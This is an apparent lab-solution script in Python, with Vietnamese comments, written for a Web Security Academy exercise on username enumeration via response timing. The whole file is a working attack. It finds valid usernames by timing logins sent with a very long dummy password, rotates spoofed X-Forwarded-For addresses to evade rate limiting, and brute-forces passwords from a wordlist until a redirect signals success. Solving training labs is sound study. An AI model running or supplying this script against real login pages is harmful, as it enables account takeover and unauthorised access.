# python authentication_solution_3.py -t https://0a8e001004e43b9680be3fb5006c00bc.web-security-academy.net/ -U credentials\usernames.txt -P credentials\passwords.txt --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import sys

class AuthenticationExploit:
    def __init__(self, target_url, usernames, passwords, proxy=None):
        self.url = target_url.rstrip('/')
        self.usernames = usernames
        self.passwords = passwords
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=False # Tự động follow redirect
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def open_file(self, path):
        try:
            with open(path, "r") as file:
                return [line.strip() for line in file.readlines()]
        except FileNotFoundError:
            print(f"[-] Không tìm thấy file: {path}")

    def login(self, username, password, headers=None, follow_redirects=False):
        login_url = f"{self.url}/login"

        data = {
            "username": username,
            "password": password,
        }

        res = self.session.post(login_url, data=data, headers=headers, follow_redirects=follow_redirects)
        
        return res

    def username_enum_with_time_delay(self, delay=4):
        file_usernames = self.open_file(self.usernames)
        password_dummy = 'a' * 1000
        found_usernames = []

        # Tạo list IP: 192.168.1.1 → 192.168.1.255
        ip_list = [f"192.168.1.{i}" for i in range(1, 256)]

        # Ghép mỗi username với 1 IP 
        # zip() truyền vào 2 lists
        for username, ip in zip(file_usernames, ip_list):
            headers = {
                "X-Forwarded-For": f"{ip}"
            }
            print(f"DEBUG: {headers}")

            start = time.time()
            self.login(username=username, password=password_dummy, headers=headers, follow_redirects=False)
            elapsed = time.time() - start

            print(f"[!] DEBUG elapsed: {elapsed:.2f}s")

            threshold = delay * 0.8
            if elapsed >= threshold:
                print(f"[+] Found valid username: {username} ({elapsed:.2f}s)")
                found_usernames.append(username)
            else:
                print(f"[-] Invalid: {username} ({elapsed:.2f}s)")

        return found_usernames

    def brute_force_password(self, username):
        file_passwords = self.open_file(self.passwords)
        ip_list = [f"192.168.1.{i}" for i in range(1, 256)]

        for password, ip in zip(file_passwords, ip_list):
            headers = {
                "X-Forwarded-For": f"{ip}"
            }

            res = self.login(username=username, password=password, headers=headers, follow_redirects=False)
            if res.status_code == 302:
                print(f"[+] Found valid password: {password}")
                return password
        return None

def main():
    parser = argparse.ArgumentParser(description="Lab: Username enumeration via response timing")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-U", "--usernames", required=True, help="Usernames wordlist")
    parser.add_argument("-P", "--passwords", required=True, help="Password wordlist")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.usernames, args.passwords, args.proxy)
    found_usernames = exploit_bot.username_enum_with_time_delay()

    if len(found_usernames) == 0:
        print(f"[*] Not Found usernames")
        sys.exit(1)

    username = found_usernames[0]

    print(f"[*] Found usernames: {username}")
    password = exploit_bot.brute_force_password(username=username)

    res = exploit_bot.login(username=username, password=password, follow_redirects=True)
    if 'Log out' in res.text:
        print(f"[*] Solved lab!")

if __name__ == "__main__":
    main()
